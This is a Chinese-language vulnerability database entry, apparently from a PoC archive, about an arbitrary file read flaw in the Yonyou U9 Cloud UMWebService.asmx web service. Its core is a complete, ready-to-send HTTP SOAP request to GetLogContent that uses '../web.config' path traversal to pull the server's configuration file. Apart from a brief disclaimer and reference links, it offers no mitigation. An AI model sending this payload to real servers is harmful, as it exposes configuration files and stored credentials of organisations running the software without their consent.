---
title: 用友 U9 Cloud UMWebService.asmx 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 用友
product: 用友U9
published: '2024-03-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/f9a55d04-c763-4381-986a-ffcce25ba976
biupoc_url: https://poc.biu.life/ti/nG0nHqmTTi6XhzZA8q0PAOMXi97Y4wlY2vVre3u_F45wddPrMcCDkfQ_EBM8ZBTEofj1Ssm66-GHnqhKX--wImkMtDMSoNzro-9gFmaNUsXVDMsrlA
references:
- https://blog.csdn.net/2301_77442655/article/details/140190886
- https://cn-sec.com/archives/2537731.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU9-UMWebService.asmx%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.tutusec.com/843.html
- https://blog.csdn.net/qq_36334672/article/details/136449407
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU9-UMWebService.asmx%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2917056.html
---

# 用友 U9 Cloud UMWebService.asmx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nG0nHqmTTi6XhzZA8q0PAOMXi97Y4wlY2vVre3u_F45wddPrMcCDkfQ_EBM8ZBTEofj1Ssm66-GHnqhKX--wImkMtDMSoNzro-9gFmaNUsXVDMsrlA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：用友U9
- **收录日期**：2024-03-21
- **PoC 状态**：Public

## 描述

用友U9-UMWebService.asmx存在文件读取漏洞，利用该接口可读取服务器端任意文件。

## PoC

```http
POST /u9/OnLine/UMWebService.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.158 Safari/537.36
Connection: close
Content-Length: 381
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/GetLogContent"
Accept-Encoding: gzip

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetLogContent xmlns="http://tempuri.org/">
      <fileName>../web.config</fileName>
    </GetLogContent>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2024/2024_用友-u9-cloud-umwebservice-asmx-任意文件读取漏洞.http`](../../pocs/2024/2024_用友-u9-cloud-umwebservice-asmx-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/f9a55d04-c763-4381-986a-ffcce25ba976
- https://blog.csdn.net/2301_77442655/article/details/140190886
- https://cn-sec.com/archives/2537731.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU9-UMWebService.asmx%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.tutusec.com/843.html
- https://blog.csdn.net/qq_36334672/article/details/136449407
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU9-UMWebService.asmx%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2917056.html
